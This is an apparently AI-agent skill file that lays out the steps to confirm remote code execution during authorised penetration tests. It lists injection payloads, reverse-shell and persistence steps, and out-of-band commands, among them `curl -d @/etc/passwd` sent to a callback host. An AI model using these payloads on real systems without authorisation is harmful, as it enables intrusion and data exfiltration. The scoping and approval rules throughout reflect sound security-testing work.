---
name: rce
description: "Invoke when a suspected remote code execution sink (command injection, SSTI, deserialization, file upload, LFI chain, expression injection) needs end-to-end confirmation: prove code execution with the smallest harmless command first, handle blind/time/OOB, then decide shell/reverse-shell only when in scope."
---

# Remote Code Execution (RCE) — End-to-End Confirmation

Companion to `command-injection`, `ssti`, `deserialization`, `file-upload`, `lfi-traversal`, `dns-rebinding` and `payload-c2`. A crash, a reflected template expression, or a delay alone is a lead; a **command whose output you can read** (in-band or OOB) is confirmation.

## Phase 1: find and classify the sink

- Injection classes: OS command (`;`, `|`, `$()`, backticks), template/expression (`{{7*7}}`, `${7*7}`), deserialization (`__reduce__`, gadget chain), file upload (webshell), LFI→log/session poisoning, SQL→`COPY TO PROGRAM`/`xp_cmdshell` (only if DB engine+prio), SSRF→internal exec endpoint.
- Language/runtime fingerprint: error text, stack traces, headers (`X-Powered-By`), file paths (`/var/www`, `php`, `node`, `java`, `python`), response timing.
- Read the class skill first; use its exact payload ladder and bypass flags.

## Phase 2: confirm execution (minimal, harmless)

1. **In-band**: `id`, `whoami`, `hostname`, `uname -a` — confirm output appears in the response. Nothing destructive.
2. **Blind time**: `sleep 3` / `ping -c 3 127.0.0.1` paired with baseline timing (repeat 3×, compare).
3. **OOB**: `; curl http://<oast>/$(whoami)` or DNS lookup via `oast_new`/`oast_poll` — listener owned by the operator; never a third-party service without approval.
4. **Blind exfil**: `$(cat /etc/hostname | base64)` in a callback URL, or `curl -d @/etc/passwd http://<oast>/`.
5. Write the first proof to a fact/finding immediately (`record_fact`/`report_finding` with `reproduction`; bind traffic). Do not wait until the end.

## Phase 3: escalate only as far as the goal needs

- Read files: `cat /etc/passwd`, config/env, app source (bounded, grep the interesting lines; don't dump huge files into the fact).
- Persistence/exfil/FQDN exfil only if engagement allows (see `backdoor-shell` for persistence approval gate).
- Reverse shell / interactive shell: only after in-band or OOB proof and when the worker can receive (check egress listener reachability and port; `payload-c2`). Prefer the one-liner; no blind payloads.
- Never run `rm`, `mv`, service restarts, `shutdown`, or disk writes unless explicitly authorized and reversible; record any file path you touch.

## Phase 4: prove and clean up

- Evidence: exact request + response showing output (`id`/marker), or OOB hit (token/time/method/remote IP from `oast_poll`), plus the runtime context (user, hostname, cwd).
- If a file/webshell/shell was uploaded: record path, content hash, cleanup status (delete if authorized, or note persistence).
- Bind traffic + reproduction; `record_capability` if code execution is held (verified by a proving fact/finding).

## Worker checklist

- [ ] Class skill loaded and its payload ladder followed before custom payloads
- [ ] Smallest harmless proof first (`id`/`whoami`/`sleep`/OAST); baseline timing recorded for blind
- [ ] OOB uses operator-owned listener (`oast_new`/`oast_poll`); hit recorded
- [ ] No destructive command; no service restart; no blind reverse shell
- [ ] Persistence only if authorized (`backdoor-shell`); cleanup done/noted
- [ ] `report_finding` only after output/execution proof; traffic + reproduction bound

## Penetration testing checklist

- [ ] Sink class and runtime identified
- [ ] In-band OR time-based OR OOB confirmation (or all applicable) attempted
- [ ] Bypass ladder walked (filter/WAF/encoding) before declaring dead
- [ ] Impact measured (command output / file read / session) within scope
- [ ] Evidence carries request, output and runtime context; capability bound
- [ ] No destructive/persistent action without approval
